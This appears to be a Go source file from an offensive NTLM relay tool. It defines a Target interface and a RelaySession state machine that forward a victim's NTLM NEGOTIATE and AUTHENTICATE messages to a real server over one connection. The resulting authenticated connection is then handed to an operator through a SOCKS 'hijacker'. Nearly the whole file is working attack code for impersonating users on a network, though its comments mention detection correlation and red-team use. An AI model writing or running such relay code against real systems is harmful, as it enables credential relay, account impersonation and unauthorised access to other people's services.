package relay

import (
	"fmt"
	"sync"
)

// Target is the authenticated leg of a relay: the connection to the REAL target
// that we drive using the victim's NTLM tokens. It is transport-specific (the
// Stage-1 implementation is HTTP, see http_target.go); SMB2/LDAP targets would
// implement the same interface.
//
// The three methods mirror the NTLM handshake and MUST all execute on a single
// underlying connection — NTLM authenticates the connection, so the same conn
// that carried the AUTHENTICATE is the one the hijack reuses.
type Target interface {
	// Negotiate forwards the victim's Type-1 to the target and returns the
	// target's Type-2 (challenge) blob, holding the underlying connection open.
	Negotiate(type1 []byte) (type2 []byte, err error)

	// Authenticate forwards the victim's Type-3 on the SAME connection. A nil
	// error means the connection is now authenticated as the victim.
	Authenticate(type3 []byte) error

	// Hijacker returns the handle the SOCKS layer uses to issue operator
	// requests over the authenticated connection. Only valid after a successful
	// Authenticate.
	Hijacker() (Hijacker, error)

	// Close tears down the target connection and scrubs state.
	Close() error
}

// sessionState is the relay handshake state.
type sessionState int

const (
	stateInit          sessionState = iota // created, nothing forwarded yet
	stateChallenged                        // Type-1 forwarded, Type-2 obtained
	stateAuthenticated                     // Type-3 forwarded, target authed
	stateFailed
	stateClosed
)

func (s sessionState) String() string {
	switch s {
	case stateInit:
		return "init"
	case stateChallenged:
		return "challenged"
	case stateAuthenticated:
		return "authenticated"
	case stateFailed:
		return "failed"
	case stateClosed:
		return "closed"
	default:
		return "unknown"
	}
}

// RelaySession drives ONE victim authentication through to an authenticated
// target connection. It is transport-agnostic on the capture side: an HTTP or
// (future) SMB2 front-end feeds it the victim's Type-1/Type-3 blobs and relays
// back the Type-2 it returns.
//
// The state machine enforces strict ordering and message typing so a malformed
// or out-of-order capture cannot drive the target leg into an undefined state.
type RelaySession struct {
	ID     string
	target Target

	mu    sync.Mutex
	state sessionState

	// Captured metadata (never secrets — NTLM responses are not stored).
	VictimHint string  // e.g. "10.0.0.9" or a workstation name from the capture
	challenge  [8]byte // server challenge, for detection correlation/logging
}

// NewRelaySession creates a session bound to a target leg.
func NewRelaySession(id string, target Target) *RelaySession {
	return &RelaySession{ID: id, target: target, state: stateInit}
}

// OfferChallenge takes the victim's Type-1 (NEGOTIATE), forwards it to the
// target, and returns the target's Type-2 (CHALLENGE) to relay back to the
// victim. Must be called exactly once, first.
func (s *RelaySession) OfferChallenge(type1 []byte) ([]byte, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.state != stateInit {
		return nil, fmt.Errorf("relay: OfferChallenge in state %s", s.state)
	}
	if err := classifyExpect(type1, MsgNegotiate); err != nil {
		s.state = stateFailed
		return nil, err
	}
	type2, err := s.target.Negotiate(type1)
	if err != nil {
		s.state = stateFailed
		return nil, fmt.Errorf("relay: target negotiate: %w", err)
	}
	if err := classifyExpect(type2, MsgChallenge); err != nil {
		s.state = stateFailed
		return nil, fmt.Errorf("relay: target returned non-challenge: %w", err)
	}
	if c, cerr := ServerChallenge(type2); cerr == nil {
		s.challenge = c
	}
	s.state = stateChallenged
	return type2, nil
}

// CompleteAuth takes the victim's Type-3 (AUTHENTICATE) and forwards it to the
// target on the same connection. On success the target leg is authenticated and
// ready to hijack.
func (s *RelaySession) CompleteAuth(type3 []byte) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.state != stateChallenged {
		return fmt.Errorf("relay: CompleteAuth in state %s", s.state)
	}
	if err := classifyExpect(type3, MsgAuthenticate); err != nil {
		s.state = stateFailed
		return err
	}
	if err := s.target.Authenticate(type3); err != nil {
		s.state = stateFailed
		return fmt.Errorf("relay: target authenticate: %w", err)
	}
	s.state = stateAuthenticated
	return nil
}

// Authenticated reports whether the target leg is authenticated and hijackable.
func (s *RelaySession) Authenticated() bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.state == stateAuthenticated
}

// Challenge returns the server challenge observed on this relay (for detection
// correlation / audit). Zero value until a challenge has been relayed.
func (s *RelaySession) Challenge() [8]byte {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.challenge
}

// Hijacker returns the operator-side handle for the authenticated session.
func (s *RelaySession) Hijacker() (Hijacker, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.state != stateAuthenticated {
		return nil, fmt.Errorf("relay: session not authenticated (state %s)", s.state)
	}
	return s.target.Hijacker()
}

// Close tears down the session and its target connection.
func (s *RelaySession) Close() error {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.state == stateClosed {
		return nil
	}
	s.state = stateClosed
	return s.target.Close()
}
